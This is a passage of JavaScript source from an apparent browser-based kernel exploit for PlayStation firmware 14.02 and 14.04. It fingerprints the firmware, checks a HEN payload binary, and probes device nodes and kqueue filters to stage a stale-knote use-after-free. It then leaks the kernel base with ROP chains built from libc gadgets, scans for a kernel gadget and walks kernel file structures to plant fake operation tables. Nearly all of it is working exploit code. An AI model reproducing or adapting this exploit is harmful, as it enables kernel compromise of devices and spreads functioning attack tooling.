    if (q < 0) {
      out.push({ filt: filt, add: -99, addErr: host().errno(), del: -99, delErr: 0 });
      continue;
    }
    const ev = alloc(32);
    ev.u8.fill(0);
    ev.dv.setUint32(0, fd >>> 0, true);
    ev.dv.setUint32(4, 0, true);
    ev.dv.setUint16(8, filt & 0xFFFF, true);
    ev.dv.setUint16(10, 0x0001, true);   // EV_ADD
    const add = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const addErr = host().errno();
    ev.dv.setUint16(10, 0x0002, true);   // EV_DELETE
    const del = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const delErr = host().errno();
    sc(S.close, q);
    out.push({ filt: filt, add: add, addErr: addErr, del: del, delErr: delErr });
  }
  sc(S.close, fd);
  return { filters: out, mode: mode };
}

function logAttachProbe(res) {
  for (let i = 0; i < res.filters.length; i++) {
    const r = res.filters[i];
    const f = (r.filt & 0x8000) ? (r.filt - 0x10000) : r.filt;
    say("[kq-attach] /dev/dce filt=" + f + " ADD=" + r.add
        + (r.add === 0 ? "" : "/e" + r.addErr)
        + " DEL=" + r.del
        + (r.del === 0 ? "  (knote linked)" : "/e" + r.delErr + "  (no knote)"));
  }
}

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  const ua = navigator.userAgent || "";
  const fw = detectFw();
  const is1404 = fw === "14.04";
  const is1402 = fw === "14.02";
  _is1404 = is1404;
  say("[fw] " + fw + " (forced=" + (cfg("fw", "") ? "yes" : "no")
      + ", ua=" + (ua || "none") + ")");

  // ?payload=kdump (or ?mode=dump) loads Eversion's kernel dumper instead of HEN.
  const wantDump = !!(
    ctx.params &&
    (ctx.params.get("payload") === "kdump" || ctx.params.get("mode") === "dump")
  );

  // ---- route config -------------------------------------------------------
  // 14.04 door: /dev/dce (the dce cdev registers the private kevent filters
  // that 14.04 accepts).  Our f_ops plant + ioctl trigger is unchanged; only
  // the probe descriptor and the knote filter change.  If the door refuses we
  // fall back to the pipe read end, so a bad dce open cannot kill the run.
  // 14.02 (legacy table) keeps the device scan it was written for.
  if (is1404) {
    const _rCfg = String(cfg("route", "")).toLowerCase();
    const _devCfg = String(cfg("dev", ""));
    const _filtCfg = String(cfg("filt", ""));
    // dce is the primary route again: the earlier misses were caused by the
    // two-fd close, not by the door. take() now closes the SAME fd the knote
    // was armed on, which is the only close that detaches it. route=pipe keeps
    // the media-pack pipe sequence available as a fallback.
    if (_rCfg === "pipe") {
      _routeCfg = "pipe";
      _forceDev = null;
      _kqDevice = null;
      _kqFilter = 0xFFFF;
      say("[route] 14.04: PIPE route forced (route=pipe)");
      say("[route] 14.04: PIPE sequence (pipe -> dup -> kqueue EVFILT_READ)");
    } else {
      _routeCfg = "dce";
      _forceDev = _devCfg || DCE_PATH;
      _kqDevice = _forceDev;
      let f = 0;
      if (_filtCfg !== "") {
        if (_filtCfg.toLowerCase() === "read") f = 0xFFFF;
        else if (_filtCfg.toLowerCase() === "write") f = 0xFFFE;
        else {
          f = parseInt(_filtCfg, 10);
          if (!isFinite(f) || f >= 0) f = -17;
        }
        _kqFilterLocked = true;
      } else {
        f = DCE_FILTERS[(_dceFilterIdx++) % DCE_FILTERS.length];
      }
      _kqFilter = f & 0xFFFF;
      say("[route] 14.04: DCE door " + _kqDevice + " filt=" + f
          + "  (single-fd plant: close the armed fd itself)");
      say("[route] dce filters: " + DCE_FILTERS.join(",")
          + "  (accepted set on 14.04; -18 not used)");
    }
    say("[route] pipe tuning: object=" + TUNE.object + " sprays=" + TUNE.sprays
        + " seed=" + TUNE.seed + " spare=" + TUNE.spare
        + " batch=0 (media-pack 14.04 parity)");
  } else {
    _routeCfg = String(cfg("route", "auto")).toLowerCase();
    const _devCfg = String(cfg("dev", ""));
    _forceDev = _devCfg ? _devCfg : null;
    _kqFilter = (String(cfg("filt", "read")).toLowerCase() === "write") ? 0xFFFE : 0xFFFF;
    if (_routeCfg === "dev" && !_forceDev) {
      say("[route] route=dev needs dev=/dev/...; using auto scan");
      _routeCfg = "auto";
    }
    if (_routeCfg === "pipe") {
      _kqDevice = null;
      say("[route] forced PIPE fallback (route=pipe)");
    } else if (_forceDev) {
      _kqDevice = _forceDev;
      say("[route] forced DEVICE " + _forceDev + " filt=" + (_kqFilter === 0xFFFF ? "read" : "write"));
    } else {
      say("[route] auto scan  filt=" + (_kqFilter === 0xFFFF ? "read" : "write"));
    }
  }

  if (is1404) {
    say("Akatsuki KERNEL PORT v4: FW 14.04 — K offsets + PATCHES + BOOTSTRAP from afterglow-web (VERIFIED), swap_rbp=0x0a81418");
    Object.assign(K, K_1404);
    BOOTSTRAP = BOOTSTRAP_1404;
  } else if (is1402) {
    say("Akatsuki KERNEL PORT v3: HEN184 FW 14.02; clean-kernel 15-site byte guard");
  } else {
    say("[preflight] Unsupported user agent; refusing to run exploit");
    return false;
  }
  
  const henBin = is1404 ? "hen1404.bin" : "hen1402_184.bin";
  let preflightHen = await fetchBytes(henBin, "preflight");
  if (is1404 && (!preflightHen || !preflightHen.length)) {
    say("[preflight] hen1404.bin not found, falling back to hen1402_184.bin on 14.04 hw");
    preflightHen = await fetchBytes("hen1402_184.bin", "preflight");
  }
  if (!preflightHen || !preflightHen.length) {
    say("[preflight] HEN bin missing (tried " + henBin + "); no kernel operations performed");
    return false;
  }
  if (!is1404 && preflightHen.length !== 764096) {
    say("[preflight] hen1402_184.bin wrong size " + preflightHen.length + " (expected 764096); no kernel operations performed");
    return false;
  }
  if (preflightHen[0] !== 0xE9) {
    say("[preflight] HEN bin does not start with jmp (0xE9); not a raw payload, refusing");
    return false;
  }
  say("[preflight] HEN bin OK (" + preflightHen.length + " bytes, " + henBin + ")");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");

  // dce: verify the selected filter actually links a knote. ADD=0 alone only
  // means the filter id passed lookup; EV_DELETE=0 proves a knote existed.
  // Auto-pick the first candidate that holds, or fall back to EVFILT_READ.
  if (is1404 && _routeCfg === "dce" && !_kqFilterLocked) {
    const attach = probeKnoteAttach();
    if (attach.reason) {
      say("[kq-attach] skipped: " + attach.reason);
    } else {
      logAttachProbe(attach);
      let good = null;
      for (let i = 0; i < attach.filters.length; i++) {
        if (attach.filters[i].del === 0) { good = attach.filters[i]; break; }
      }
      if (good) {
        _kqFilter = good.filt & 0xFFFF;
        say("[kq-attach] selected filt="
            + ((_kqFilter & 0x8000) ? (_kqFilter - 0x10000) : _kqFilter)
            + " (EV_DELETE succeeded -- knote was linked)");
      } else {
        say("[kq-attach] WARNING: no dce filter linked a knote; the stale-knote"
            + " plant cannot work on this boot");
      }
    }
  }

  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

  
  if (!is1404) {
    const cloneFd0 = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
    const cloneFd1 = cloneFd0 < 0 ? sc(S.open, cstr("/dev/dipsw").at, 2).i32 : cloneFd0;
    const cloneOk  = cloneFd1 >= 0;
    if (cloneOk) sc(S.close, cloneFd1);
    
    let multiCount = 0;
    const multiTemps2 = [];
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiCount++; multiTemps2.push(fd); } else break;
    }
    for (let i = 0; i < multiTemps2.length; i++) sc(S.close, multiTemps2[i]);
    
    let kqOk = false;
    if (cloneOk) {
      const probeFd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (probeFd >= 0) {
        const probeQ = sc(S.kqueue).i32;
        if (probeQ >= 0) {
          const kev = alloc(32);
          kev.dv.setUint32(0, probeFd >>> 0, true);
          kev.dv.setUint32(4, 0, true);
          kev.dv.setUint16(8, _kqFilter & 0xFFFF, true);       
          kev.dv.setUint16(10, 0x0001, true);       
          kev.dv.setUint32(12, 0, true);
          kev.u8.fill(0, 16, 32);
          const armRv = sc(S.kevent, probeQ, kev.at, 1, 0, 0, 0).i32;
          kqOk = (armRv === 0);
          say("[preflight] dipsw kqueue EVFILT_READ: " + (kqOk ? "ok" : "FAILED rv=" + armRv + " errno=" + host().errno()));
          sc(S.close, probeQ);
        }
        sc(S.close, probeFd);
      }
    }

    // Forced device (route=dev&dev=...): verify it honours the chosen filter.
    let forcedOk = false;
    if (_forceDev && _routeCfg !== "pipe") {
      const ffd0 = sc(S.open, cstr(_forceDev).at, 0).i32;
      const ffd = ffd0 < 0 ? sc(S.open, cstr(_forceDev).at, 2).i32 : ffd0;
      if (ffd < 0) {
        say("[route] forced device " + _forceDev + " open FAILED e=" + host().errno() + " -- auto scan");
        _forceDev = null; _kqDevice = null;
      } else {
        const fq = sc(S.kqueue).i32;
        let frv = -99, ferr = 0;
        if (fq >= 0) {
          const fe = alloc(32);
          fe.dv.setUint32(0, ffd >>> 0, true);
          fe.dv.setUint32(4, 0, true);
          fe.dv.setUint16(8, _kqFilter & 0xFFFF, true);
          fe.dv.setUint16(10, 0x0001, true);
          fe.dv.setUint32(12, 0, true);
          fe.u8.fill(0, 16, 32);
          frv = sc(S.kevent, fq, fe.at, 1, 0, 0, 0).i32;
          ferr = host().errno();
          sc(S.close, fq);
        }
        if (frv === 0) {
          _kqDevice = _forceDev;
          forcedOk = true;
          say("[route] forced device " + _forceDev + " kqfilter="
              + (_kqFilter === 0xFFFF ? "READ" : "WRITE") + " OK -- pinned");
        } else {
          say("[route] forced device " + _forceDev + " kqfilter FAILED rv=" + frv
              + " e=" + ferr + " -- auto scan");
          _forceDev = null; _kqDevice = null;
        }
        sc(S.close, ffd);
      }
    }

    if (!kqOk && _routeCfg !== "pipe" && !forcedOk) {
      say("[preflight] dipsw has no kqueue support — running expanded probe ...");

      
      const kqTest = function (fd, filt) {
        const tq = sc(S.kqueue).i32;
        if (tq < 0) return -99;
        const te = alloc(32);
        te.dv.setUint32(0, fd >>> 0, true);
        te.dv.setUint32(4, 0, true);
        te.dv.setUint16(8, filt & 0xFFFF, true);  
        te.dv.setUint16(10, 0x0001, true);         
        te.dv.setUint32(12, 0, true);
        te.u8.fill(0, 16, 32);
        const rv = sc(S.kevent, tq, te.at, 1, 0, 0, 0).i32;
        sc(S.close, tq);
        return rv;
      };

      
      {
        const pbuf = alloc(8);
        const prv = sc(S.pipe, pbuf.at).i32;
        if (prv === 0) {
          const prd = pbuf.dv.getInt32(0, true);
          const pwr = pbuf.dv.getInt32(4, true);
          const rdRv = kqTest(prd, 0xFFFF);   
          const wrRv = kqTest(pwr, 0xFFFE);   
          say("[kq-probe] pipe read-end kqueue READ=" + (rdRv === 0 ? "OK" : "FAIL rv=" + rdRv)
              + "  write-end WRITE=" + (wrRv === 0 ? "OK" : "FAIL rv=" + wrRv));
          sc(S.close, prd); sc(S.close, pwr);
        } else {
          say("[kq-probe] pipe() FAILED rv=" + prv + " errno=" + host().errno());
        }
      }

      
      {
        const sfd = sc(S.socket, 2, 2, 0).i32;  
        if (sfd >= 0) {
          const srdRv = kqTest(sfd, 0xFFFF);
          const swrRv = kqTest(sfd, 0xFFFE);
          say("[kq-probe] socket(UDP) READ=" + (srdRv === 0 ? "OK" : "FAIL rv=" + srdRv)
              + "  WRITE=" + (swrRv === 0 ? "OK" : "FAIL rv=" + swrRv));
          sc(S.close, sfd);
        }
        const tfd = sc(S.socket, 2, 1, 0).i32;  
        if (tfd >= 0) {
          const trdRv = kqTest(tfd, 0xFFFF);
          const twrRv = kqTest(tfd, 0xFFFE);
          say("[kq-probe] socket(TCP) READ=" + (trdRv === 0 ? "OK" : "FAIL rv=" + trdRv)
              + "  WRITE=" + (twrRv === 0 ? "OK" : "FAIL rv=" + twrRv));
          sc(S.close, tfd);
        }
      }

      
      {
        const spbuf = alloc(8);
        const sprv = sc(S.socketpair, 1, 1, 0, spbuf.at).i32;  
        if (sprv === 0) {
          const sp0 = spbuf.dv.getInt32(0, true);
          const sp1 = spbuf.dv.getInt32(4, true);
          const sp0r = kqTest(sp0, 0xFFFF);
          const sp0w = kqTest(sp0, 0xFFFE);
          say("[kq-probe] socketpair(UNIX) fd0 READ=" + (sp0r === 0 ? "OK" : "FAIL")
              + " WRITE=" + (sp0w === 0 ? "OK" : "FAIL"));
          sc(S.close, sp0); sc(S.close, sp1);
        } else {
          say("[kq-probe] socketpair() FAILED rv=" + sprv + " errno=" + host().errno());
        }
      }

      
      const kqCandidates = [
        "/dev/apm", "/dev/notification0", "/dev/notification1",
        "/dev/random", "/dev/urandom", "/dev/null", "/dev/zero", "/dev/rng",
        "/dev/crypto", "/dev/dce", "/dev/hdmi", "/dev/camera",
        "/dev/dmem0", "/dev/dmem1", "/dev/dmem2", "/dev/gc",
        "/dev/ajm", "/dev/av_control", "/dev/icc_power", "/dev/icc_configuration",
        "/dev/sbl_srv", "/dev/mbus_kmod", "/dev/console", "/dev/tty",
        "/dev/ptmx", "/dev/bpf", "/dev/bpf0",
        "/dev/hmd_cmd", "/dev/hmd_snsr", "/dev/uart_icc",
        "/dev/nvhost-ctrl", "/dev/syscon", "/dev/acpi",
        "/dev/pfskey", "/dev/srtc", "/dev/bluetooth",
        "/dev/notification_server", "/dev/aout0", "/dev/aout1",
        "/dev/mixer0", "/dev/dsp0", "/dev/cd0",
        
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      for (let ci = 0; ci < kqCandidates.length; ci++) {
        const cpath = kqCandidates[ci];
        const cfd = sc(S.open, cstr(cpath).at, 0).i32;
        const cfd2 = cfd < 0 ? sc(S.open, cstr(cpath).at, 2).i32 : cfd;
        if (cfd2 < 0) { say("[kq-probe] " + cpath + " open=NO e=" + host().errno()); continue; }
        const rr = kqTest(cfd2, 0xFFFF);  
        const wr = kqTest(cfd2, 0xFFFE);  
        const tag = (rr === 0 ? "RD=OK" : "RD=NO") + " " + (wr === 0 ? "WR=OK" : "WR=NO");
        if (rr === 0 || wr === 0) {
          
          const extras = [];
          for (let mi = 0; mi < 4; mi++) {
            const mfd = sc(S.open, cstr(cpath).at, 0).i32;
            if (mfd >= 0) extras.push(mfd); else break;
          }
          say("[kq-probe] " + cpath + " " + tag + " multi=" + (extras.length + 1) + " *** HIT ***");
          for (let mi = 0; mi < extras.length; mi++) sc(S.close, extras[mi]);
          
          const primary = (_kqFilter === 0xFFFF) ? rr : wr;
          if (!_kqDevice && primary === 0 && extras.length >= 1) {
            _kqDevice = cpath;
            say("[kq-probe] >>> selected " + cpath + " as UAF device ("
                + (_kqFilter === 0xFFFF ? "READ" : "WRITE") + " + multi-open)");
          }
        } else {
          say("[kq-probe] " + cpath + " " + tag);
        }
        sc(S.close, cfd2);
      }
    }

    say("[preflight] dipsw clone=" + (cloneOk ? "ok" : ("REFUSED errno=" + host().errno()))
        + " rdwr=" + (cloneFd0 < 0 && cloneFd1 >= 0 ? "needed" : "not-needed")
        + " multi-open=" + multiCount + "/4"
        + " kqueue=" + (kqOk ? "ok" : "UNSUPPORTED")
        + " route=" + _routeCfg
        + " filt=" + (_kqFilter === 0xFFFF ? "read" : "write")
        + (_kqDevice ? " device=" + _kqDevice : ""));
    if (!cloneOk) {
      say("[preflight] /dev/dipsw refused -- running device probe to find alternative UAF source");
      
      const probes = [
        "/dev/dipsw",
        "/dev/crypto",
        "/dev/nvhost-ctrl",
        "/dev/gc",
        "/dev/hmd_cmd",
        "/dev/hmd_snsr",
        "/dev/icc_power",
        "/dev/icc_configuration",
        "/dev/uart_icc",
        "/dev/sbl_srv",
        "/dev/dmem0",
        "/dev/dmem1",
        "/dev/dmem2",
        "/dev/null",
        "/dev/zero",
        "/dev/random",
        "/dev/urandom",
        "/dev/console",
        "/dev/dce",
        "/dev/hdmi",
        "/dev/camera",
        "/dev/syscon",
        "/dev/acpi",
        "/dev/pfskey",
        "/dev/rng",
        "/dev/srtc",
        "/dev/notification_server",
        "/dev/bluetooth",
        
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      const ok = [], refused = [];
      for (let pi = 0; pi < probes.length; pi++) {
        const pfd = sc(S.open, cstr(probes[pi]).at, 0).i32;
        if (pfd >= 0) { ok.push(probes[pi]); sc(S.close, pfd); }
        else { refused.push(probes[pi] + ":e" + host().errno()); }
      }
      say("[devprobe] OPEN:    " + (ok.length ? ok.join("  ") : "(none)"));
      say("[devprobe] REFUSED: " + refused.slice(0, 10).join("  "));
      if (refused.length > 10) say("[devprobe] REFUSED(cont): " + refused.slice(10).join("  "));
      if (!is1404) {
        say("[preflight] /dev/dipsw refused -- cannot continue until alternative spray is wired in");
        return false;
      }
      if (_kqDevice) {
        say("[preflight] device " + _kqDevice + " for UAF (kqfilter confirmed)");
      } else {
        say("[preflight] no kqfilter device found -- pipe fallback (spray will likely miss)");
      }
    }
  } else if (_routeCfg === "dce" && _kqDevice) {
    // 14.04 dce preflight: open the door, confirm the selected private filter
    // is accepted, then close the kqueue (disarm) before the fd. Read-only.
    const fsigned = (_kqFilter & 0x8000) ? (_kqFilter - 0x10000) : _kqFilter;
    let dceFd = sc(S.open, cstr(_kqDevice).at, 2).i32;
    let dceMode = "rw";
    if (dceFd < 0) { dceFd = sc(S.open, cstr(_kqDevice).at, 0).i32; dceMode = "ro"; }
    if (dceFd < 0) {
      say("[preflight] dce door " + _kqDevice + " refused e=" + host().errno()
          + " -- pipe fallback");
      _kqDevice = null; _routeCfg = "pipe";
    } else {
      const dq = sc(S.kqueue).i32;
      let drv = -99, derr = 0;
      if (dq >= 0) {
        const de = alloc(32);
        wipe(de, 32);
        de.dv.setUint32(0, dceFd >>> 0, true);
        de.dv.setInt16(8, fsigned, true);
        de.dv.setUint16(10, 0x0001, true);
        drv = sc(S.kevent, dq, de.at, 1, 0, 0, 0).i32;
        derr = host().errno();
        sc(S.close, dq);
      }
      sc(S.close, dceFd);
      say("[preflight] dce door " + _kqDevice + " " + dceMode
          + " filt=" + fsigned
          + " kqfilter=" + (drv === 0 ? "OK" : ("FAILED rv=" + drv + " e=" + derr))
          + " -- pipe fallback ready");
      if (drv !== 0) {
        say("[preflight] dce filter " + fsigned + " not accepted -- pipe fallback");
        _kqDevice = null; _routeCfg = "pipe";
      }
    }
  } else {
    say("[preflight] 14.04: PIPE route (forced) -- skipping dce door");
  }

  const shot = shooter(gad);
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    const r = shot.take(function (c) {
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + " -- stopping here");
      return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      const rem = ((found.low - K.anchor) >>> 0) % 0x4000;
      const delta = rem <= 0x2000 ? rem : -(0x4000 - rem);
      const oldA = K.anchor;
      K.anchor += delta;
      say("[1] anchor grid-shifted " + delta + ": 0x" + oldA.toString(16) + " -> 0x" + K.anchor.toString(16));
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      // ANCHOR DIAGNOSTIC ---------------------------------------------------
      // The anchor is not a spray knob: it is the low 32 bits of a real kernel
      // pointer that lands in the grabbed window (kbase + K.anchor). A miss
      // means either (a) the window is empty because the stale knote never ran
      // the fake fops, or (b) it ran but the pointers sit off the expected
      // grid/offset. Dump enough to tell those apart on the next run.
      let nz = 0, kern = 0;
      const head = [], hits = [], res = {};
      for (let off = 0; off < TUNE.window; off += 8) {
        const q = at(off);
        if (q.low !== 0 || q.hi !== 0) nz++;
        if (q.hi === 0xffffffff && q.low !== 0xffffffff) {
          kern++;
          const rr = q.low % 0x4000;
          res[rr] = (res[rr] || 0) + 1;
          if (hits.length < 8) {
            hits.push("+" + off.toString(16) + ":" + q.low.toString(16)
              + "(r" + rr.toString(16) + ")");
          }
        }
        if (off < 0x40) head.push(q.hi.toString(16) + ":" + q.low.toString(16));
      }
      const topRes = Object.keys(res)
        .sort(function (a, b) { return res[b] - res[a]; })
        .slice(0, 4)
        .map(function (k) { return "0x" + Number(k).toString(16) + "x" + res[k]; });
      say("[1] win head " + head.join(" "));
      say("[1] win scan: nonzero=" + nz + "/" + (TUNE.window / 8)
          + " kernel-ptrs=" + kern
          + (hits.length ? (" first " + hits.join(" ")) : ""));
      say("[1] win residues: " + (topRes.length ? topRes.join(" ") : "none")
          + "  (want 0x2c30 for a 0x4000-aligned kbase)");
      say("[1] win verdict: " + (nz === 0
          ? "EMPTY -- stale knote never executed the fake fops"
          : (kern === 0
            ? "data but no kernel pointers -- grabbed the wrong object"
            : "kernel pointers present -- anchor grid/offset is the problem")));
      // --------------------------------------------------------------------
      if (r === null && shot.sprayed === 0) {
        if (is1404) {
          say("    dce/pipe route could not arm -- why: " + (shot.why || "unknown"));
          say("    check [preflight] dce door ... and the [probe] 14.04 dce + pipe lines from step 2");
        } else {
          say("    no free apm unit left -- why: " + (shot.why || "unknown"));
          say("    if why=clone-refused: /dev/dipsw not available on this fw/boot");
          say("    if why=second/third open refused: dipsw multi-open limit hit (try again)");
        }
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    STATE.base = kbase;
    say("    base " + text(kbase));
  }

  {
    const SCAN_WIN = 0x1000;
    const SCAN_PRE = 0x200;
    const scanBuf = alloc(SCAN_WIN + 16);
    wipe(scanBuf, SCAN_WIN + 16);
    const scanRef = alloc(16);
    pokeAt(scanRef, 0, plus(kbase, K.swap_rbp - SCAN_PRE));

    const scanR = shot.take(function (c) {
      c.load_rax(scanRef.at);
      c.grab(scanBuf.at, SCAN_WIN);
    }, 0x400);

    say("[1b] gadget scan: " + (scanR === null ? ("null -- " + shot.why) : ("chain=" + scanR)));

    if (ran(scanR)) {
      const sb = rdbuf(scanBuf.at, SCAN_WIN);
      let hit = -1;
      for (let i = 0; i < SCAN_WIN - 2; i++) {
        if (sb[i] === 0x4E && sb[i + 1] === 0x95 && sb[i + 2] === 0xC3) { hit = i; break; }
      }
      if (hit >= 0) {
        const realRVA = K.swap_rbp - SCAN_PRE + hit;
        const delta = realRVA - K.swap_rbp;
        say("[1b] swap_rbp at scan+" + hit + " rva=0x" + realRVA.toString(16)
            + (delta !== 0 ? (" (shifted " + delta + ")") : " (same)"));
        K.swap_rbp = realRVA;
      } else {
        say("[1b] swap_rbp 4e95c3 not in window -- using original, expect crash");
      }
    } else {
      say("[1b] scan shot missed -- using original K.swap_rbp");
    }
  }

  const kat = function (rva) { return plus(kbase, rva); };

  // ---- probe descriptor: /dev/dce door on 14.04, pipe fallback ----------
  // The probe fd only has to index fd_ofiles[] and carry a struct file whose
  // f_ops lives in kernel text.  /dev/dce is the 14.04 door; a pipe read-end
  // is the fallback.  Unlike a socket -- which sys_ioctl dispatches straight
  // through soo_ioctl -- both go through file->f_ops->fo_ioctl, so the fake
  // f_ops hook fires.
  let probe = -1, probeW = -1, node = null;
  if (_kqDevice) {
    probe = sc(S.open, cstr(_kqDevice).at, 2).i32;
    if (probe < 0) probe = sc(S.open, cstr(_kqDevice).at, 0).i32;
    if (probe >= 0) {
      node = _kqDevice;
      say("[2] probe fd " + probe + " on " + node + " (door, filt="
          + (((_kqFilter & 0x8000) ? (_kqFilter - 0x10000) : _kqFilter)) + ")");
    } else {
      say("[2] door " + _kqDevice + " refused errno=" + host().errno()
          + " -- pipe fallback");
    }
  }
  if (probe < 0 && (_routeCfg === "pipe" || _routeCfg === "dce")) {
    const pb = alloc(8);
    let rvp = sc(S.pipe, pb.at).i32;
    if (rvp !== 0 && S.pipe2 !== undefined && stubFor(S.pipe2)) {
      wipe(pb, 8);
      rvp = sc(S.pipe2, pb.at, 0).i32;
      say("[2] pipe(2) failed, pipe2(2) rv=" + rvp);
    }
    if (rvp === 0) {
      probe = pb.dv.getInt32(0, true);
      probeW = pb.dv.getInt32(4, true);
      node = "pipe(read)";
      say("[2] pipe read=" + probe + " write=" + probeW);
    }
  } else if (probe < 0) {
    for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
      probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
      if (probe >= 0) node = PROBE_NODES[i];
    }
  }
  if (probe < 0) {
    say("[2] no descriptor opened for the probe fd (door errno " + host().errno() + ")");
    return false;
  }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  const merged = ((ctx.params && ctx.params.get("shots")) || "3") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);
    c.save_rax(plus(note.at, 8));
    c.gad("load8");
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);
    c.follow(0);
    c.follow(probe * 8);
    c.save_rax(plus(note.at, 40));
    c.gad("load8");
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);
      c.gad("load8");
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
